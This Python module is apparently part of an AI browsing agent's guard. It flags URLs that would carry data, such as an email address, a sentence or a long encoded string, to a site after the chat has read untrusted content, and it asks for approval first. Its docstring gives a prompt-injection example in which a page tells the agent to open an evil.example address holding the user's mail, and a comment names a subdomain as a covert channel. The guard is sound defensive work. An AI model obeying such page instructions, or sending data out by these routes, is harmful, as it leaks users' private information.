"""Whether an address takes something along that its site should not be given.

A page can tell the agent to open ``https://evil.example/?d=<your mail>``: opening it is
sending it. So once a chat has read something it did not get from the user, an address
that carries data asks first, unless the user wrote it or it was in what the chat was
shown.

What counts as data depends on what there is to lose. After web pages alone, only what
an ordinary link never has: an email address, a sentence, a long code. Once the chat has
read the user's own files, apps or screen, anything in the address that says more than
which page it is, and any longer part of it. The site makes no difference: the page that
asks for it is on it.

Pure functions: nothing is looked up.
"""

from __future__ import annotations

import re
from collections.abc import Collection
from urllib.parse import parse_qsl, unquote, unquote_plus, urlsplit

#: A search in one of these goes to the search engine, as web_search does.
_SEARCHES = re.compile(
    r"^(?:www\.)?(?:google\.(?:com|[a-z]{2}|com?\.[a-z]{2})/search"
    r"|bing\.com/search|duckduckgo\.com/|search\.brave\.com/search"
    r"|youtube\.com/results|[a-z]{2,3}\.wikipedia\.org/w/index\.php)$"
)
_EMAIL = re.compile(r"[\w.+-]+@[\w-]+\.\w")
_WORDS = re.compile(r"\S+\s+\S+\s+\S+\s+\S+")
#: Longer than this, the part after "?" says more than which page it is.
_LONG_QUERY = 160
_LONG_PATH = 200
#: Text in a code of its own, such as base64, runs on. A title in an address is as long
#: and has a dash after every word or two.
_LONG_CODE = 48
_LONG_RUN = 16
#: The same once there is something private to lose.
_PRIVATE_PART = 20
_LONG_NAME = 20
#: Values that only say which page it is, or how to show it.
_SAYS_LITTLE = re.compile(
    r"^(?:[\d.,x-]{0,6}|[a-z]{2}(?:[-_][A-Za-z]{2})?|true|false)$"
)


def _is_code(piece: str) -> bool:
    runs = re.split(r"[-_.]", piece)
    return (
        re.fullmatch(r"[\w+/=.-]+", piece) is not None
        and len(piece) >= _LONG_CODE
        and len(piece) / len(runs) > _LONG_RUN
    )


def _same(url: str) -> str | None:
    """An address in one spelling, or None if it is none: a page may show anything."""

    try:
        parts = urlsplit(url.strip())
    except ValueError:
        return None
    host = (parts.hostname or "").removeprefix("www.")
    path = unquote(parts.path).rstrip("/")
    return f"{host}{path}?{unquote_plus(parts.query)}#{parts.fragment}"


def _is_known(url: str, user_text: str, links: Collection[str]) -> bool:
    wanted = _same(url)
    if url.strip().rstrip("/") in user_text:
        return True
    return wanted is not None and any(wanted == _same(link) for link in links)


def _by_the_user(value: str, user_text: str) -> bool:
    plain = " ".join(value.split()).casefold()
    return plain in " ".join(user_text.split()).casefold()


def carries_data(
    url: str, *, user_text: str, links: Collection[str], private: bool
) -> str | None:
    """What an address takes along, for the approval card, or None."""

    try:
        parts = urlsplit(url.strip())
        host = (parts.hostname or "").lower()
    except ValueError:
        return None  # The browser refuses it, and says why.
    if not host or _is_known(url, user_text, links):
        return None
    if _SEARCHES.match(f"{host}{parts.path}"):
        return None
    values = parse_qsl(parts.query, keep_blank_values=True)
    fragment = unquote_plus(parts.fragment)
    pieces = [
        *(piece for pair in values for piece in pair),
        *(unquote(part) for part in parts.path.split("/")),
        fragment,
        # A site can be told as much by a name of its own: ``secret.evil.example``.
        *host.split(".")[:-2],
    ]
    for piece in pieces:
        if _by_the_user(piece, user_text):
            continue
        if _EMAIL.search(piece):
            return "an email address"
        if _WORDS.search(piece):
            return "a sentence"
        if _is_code(piece):
            return "a long code"
        if private and len(piece) > _PRIVATE_PART:
            return "a lot of text"
    if len(parts.query) > _LONG_QUERY or len(parts.path) > _LONG_PATH:
        return "a lot of text"
    if private:
        for name, value in values:
            if len(name) > _LONG_NAME:
                return f'"{name[:40]}"'
            if not _SAYS_LITTLE.match(value) and not _by_the_user(value, user_text):
                return f'"{value[:40]}"'
    return None


__all__ = ["carries_data"]
